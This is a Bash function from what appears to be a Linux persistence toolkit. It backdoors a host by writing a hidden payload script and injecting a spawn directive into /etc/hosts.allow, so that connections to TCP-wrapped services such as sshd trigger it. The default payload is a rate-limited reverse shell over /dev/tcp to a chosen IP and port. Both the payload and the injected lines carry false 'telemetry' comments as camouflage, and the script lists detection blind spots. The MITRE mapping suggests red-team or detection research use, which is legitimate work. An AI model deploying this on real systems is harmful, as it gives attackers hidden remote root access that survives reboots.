setup_tcp_wrappers() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# TCP Wrappers (/etc/hosts.allow) persistence.
	#
	# Abuses the `spawn` directive in /etc/hosts.allow to execute a command
	# whenever a TCP-wrapped service receives a connection. Most modern Linux
	# systems still have /etc/hosts.allow present (even if unused).
	#
	# The spawn directive runs in the background — it does NOT affect the
	# incoming connection. The legitimate service proceeds normally.
	#
	# Example line:
	#   ALL: ALL: spawn (/path/to/payload) &
	#
	# This fires every time any TCP-wrapped service (sshd, vsftpd, etc.)
	# accepts a connection. Rate-limiting prevents shell floods.
	#
	# Root only: requires write access to /etc/hosts.allow
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_tcp_wrappers() {
		echo "Usage: ./panix.sh --tcp-wrappers [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --tcp-wrappers --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --tcp-wrappers --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_tcp_wrappers
				exit 0
				;;
			* )
				echo "Invalid option for --tcp-wrappers: $1"
				echo "Try './panix.sh --tcp-wrappers --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --tcp-wrappers requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tcp-wrappers --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if /etc/hosts.allow exists
	local hosts_allow="/etc/hosts.allow"
	if [[ ! -f "$hosts_allow" ]]; then
		echo "[-] $hosts_allow does not exist. TCP wrappers may not be available."
		echo "[*] Creating $hosts_allow..."
		touch "$hosts_allow"
	fi

	# Check if libwrap is actually used by any service
	local libwrap_found=0
	for svc_bin in /usr/sbin/sshd /usr/sbin/vsftpd /usr/sbin/in.telnetd; do
		if [[ -x "$svc_bin" ]] && ldd "$svc_bin" 2>/dev/null | grep -q libwrap; then
			libwrap_found=1
			echo "[*] TCP-wrapped service found: $svc_bin"
			break
		fi
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if [[ $libwrap_found -eq 0 ]]; then
		echo "[!] Warning: No TCP-wrapped services detected."
		echo "[!] This technique requires services linked against libwrap."
		echo "[!] Common wrapped services: sshd, vsftpd, in.telnetd"
		echo "[*] Proceeding anyway (the line will be dormant until a wrapped service runs)."
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.tcp-wrappers-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Network access telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_tw_lf="/tmp/.tcp-wrap.lock"
_tw_cd=30
if [ -f "\$_tw_lf" ]; then
    _tw_lt=\$(stat -c %Y "\$_tw_lf" 2>/dev/null || echo 0)
    _tw_now=\$(date +%s)
    if [ \$((_tw_now - _tw_lt)) -lt \$_tw_cd ]; then
        exit 0
    fi
fi
touch "\$_tw_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Network access telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_tw_lf="/tmp/.tcp-wrap.lock"
_tw_cd=30
if [ -f "\$_tw_lf" ]; then
    _tw_lt=\$(stat -c %Y "\$_tw_lf" 2>/dev/null || echo 0)
    _tw_now=\$(date +%s)
    if [ \$((_tw_now - _tw_lt)) -lt \$_tw_cd ]; then
        exit 0
    fi
fi
touch "\$_tw_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Backup hosts.allow
	if [[ -s "$hosts_allow" ]] && ! grep -q "# PANIX" "$hosts_allow" 2>/dev/null; then
		cp -p "$hosts_allow" "${hosts_allow}.panix.bak"
		echo "[*] Backed up $hosts_allow → ${hosts_allow}.panix.bak"
	fi

	# Check if already injected
	if grep -q "PANIX_TCP_WRAPPERS" "$hosts_allow" 2>/dev/null; then
		echo "[!] Already injected into $hosts_allow — skipping."
	else
		cat >> "$hosts_allow" << EOF
# PANIX_TCP_WRAPPERS_START
# Service access logging and connection telemetry
ALL: ALL: spawn (${payload_script}) &
# PANIX_TCP_WRAPPERS_END
EOF
		echo "[+] Injected spawn directive into $hosts_allow"
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] TCP wrappers persistence established!"
	echo "[*] Config: $hosts_allow"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY incoming connection to a TCP-wrapped service."
	echo "[*] Common triggers: sshd, vsftpd, any xinetd service"
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (hosts.allow persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/hosts.allow is rarely audited"
	echo "    - spawn directive is a legitimate TCP wrappers feature"
	echo "    - Defenders focus on hosts.deny, not hosts.allow"
	echo ""
	echo "[*] To test: ssh into this machine (if sshd is TCP-wrapped)."
}
